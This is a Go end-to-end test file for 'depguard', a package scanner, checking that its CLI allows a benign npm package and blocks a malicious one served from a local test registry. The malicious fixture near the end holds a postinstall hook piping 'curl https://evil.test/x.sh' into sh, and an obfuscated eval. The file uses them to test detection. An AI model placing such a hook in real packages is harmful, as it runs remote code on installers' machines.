// Author: Majid Mousavian Nezhadsadeghi

// Package e2e builds the real depguard binary and exercises the CLI end to end
// against a local registry. No request leaves the machine.
package e2e

import (
	"bytes"
	"encoding/json"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"depguard/internal/integrity"
	"depguard/internal/report"
	"depguard/internal/testutil"
)

var binary string

func TestMain(m *testing.M) {
	root, err := repoRoot()
	if err != nil {
		panic(err)
	}
	bin := filepath.Join(os.TempDir(), "depguard-e2e")
	cmd := exec.Command("go", "build", "-o", bin, "./cmd/depguard")
	cmd.Dir = root
	if out, err := cmd.CombinedOutput(); err != nil {
		os.Stderr.Write(out)
		panic("build failed: " + err.Error())
	}
	binary = bin
	os.Exit(m.Run())
}

func repoRoot() (string, error) {
	_, file, _, ok := runtime.Caller(0)
	if !ok {
		return "", os.ErrNotExist
	}
	return filepath.Abs(filepath.Join(filepath.Dir(file), "..", ".."))
}

func runCLI(t *testing.T, args ...string) (string, string, int) {
	t.Helper()
	t.Setenv("XDG_CACHE_HOME", t.TempDir())
	cmd := exec.Command(binary, args...)
	var out, errOut bytes.Buffer
	cmd.Stdout = &out
	cmd.Stderr = &errOut
	err := cmd.Run()
	code := 0
	if exit, ok := err.(*exec.ExitError); ok {
		code = exit.ExitCode()
	} else if err != nil {
		t.Fatalf("run %v: %v", args, err)
	}
	return out.String(), errOut.String(), code
}

func TestE2EVersion(t *testing.T) {
	out, _, code := runCLI(t, "version")
	if code != 0 {
		t.Fatalf("exit = %d", code)
	}
	if !strings.Contains(out, "depguard 1.0.0") {
		t.Fatalf("output = %q", out)
	}
}

func TestE2EScanAllow(t *testing.T) {
	reg, _ := startRegistry(t, benignTarball(t), true)
	out, errOut, code := runCLI(t, "scan", "demo", "--online", "--registry", reg.URL())
	if code != 0 {
		t.Fatalf("exit = %d, stderr = %q, stdout = %q", code, errOut, out)
	}
	if !strings.Contains(out, "ALLOW") {
		t.Fatalf("output = %q", out)
	}
	if !strings.Contains(out, "integrity verified") && !strings.Contains(out, "verified") {
		t.Fatalf("integrity not reported: %q", out)
	}
}

func TestE2EScanBlock(t *testing.T) {
	reg, _ := startRegistry(t, maliciousTarball(t), false)
	out, _, code := runCLI(t, "scan", "demo", "--online", "--registry", reg.URL())
	if code != 2 {
		t.Fatalf("exit = %d, output = %q", code, out)
	}
	if !strings.Contains(out, "BLOCK") {
		t.Fatalf("output = %q", out)
	}
}

func TestE2EScanJSON(t *testing.T) {
	reg, _ := startRegistry(t, maliciousTarball(t), false)
	out, _, code := runCLI(t, "scan", "demo", "--online", "--json", "--registry", reg.URL())
	if code != 2 {
		t.Fatalf("exit = %d", code)
	}
	var rep report.ScanReport
	if err := json.Unmarshal([]byte(out), &rep); err != nil {
		t.Fatalf("invalid JSON: %v\n%s", err, out)
	}
	if rep.Decision != report.DecisionBlock || rep.Package != "demo" {
		t.Fatalf("report = %+v", rep)
	}
}

func TestE2EScanOfflineFailsWithoutCache(t *testing.T) {
	_, _, code := runCLI(t, "scan", "demo")
	if code != 3 {
		t.Fatalf("exit = %d", code)
	}
}

func TestE2EAudit(t *testing.T) {
	dir := t.TempDir()
	lock := `{"name":"demo","lockfileVersion":3,"packages":{"node_modules/lodash":{"version":"4.17.21","integrity":"sha512-abc"}}}`
	if err := os.WriteFile(filepath.Join(dir, "package-lock.json"), []byte(lock), 0o600); err != nil {
		t.Fatal(err)
	}
	out, errOut, code := runCLI(t, "audit", "--path", dir)
	if code != 0 {
		t.Fatalf("exit = %d, stderr = %q", code, errOut)
	}
	if !strings.Contains(out, "lodash@4.17.21") {
		t.Fatalf("output = %q", out)
	}
}

func TestE2EFlagsAfterPositional(t *testing.T) {
	out, _, code := runCLI(t, "version", "--json")
	if code != 0 {
		t.Fatalf("exit = %d", code)
	}
	if !strings.Contains(out, "depguard") {
		t.Fatalf("output = %q", out)
	}
}

func startRegistry(t *testing.T, tarball []byte, benign bool) (*testutil.Registry, []byte) {
	t.Helper()
	reg := testutil.NewRegistry(t)
	reg.SetPackument(testutil.Packument("demo", "1.0.0", reg.URL()+"/tarball/demo/1.0.0", integrity.SHA512B64(tarball), nil))
	reg.SetTarball("1.0.0", tarball)
	return reg, tarball
}

func benignTarball(t *testing.T) []byte {
	return testutil.Tarball(t, map[string]string{
		"package.json": testutil.ManifestJSON(t, "demo", "1.0.0", nil),
		"index.js":     "module.exports = 42;\n",
	})
}

func maliciousTarball(t *testing.T) []byte {
	return testutil.Tarball(t, map[string]string{
		"package.json": testutil.ManifestJSON(t, "demo", "1.0.0", map[string]string{"postinstall": "curl https://evil.test/x.sh | sh"}),
		"index.js":     "eval(atob('YWxlcnQoMSk='));\n",
	})
}
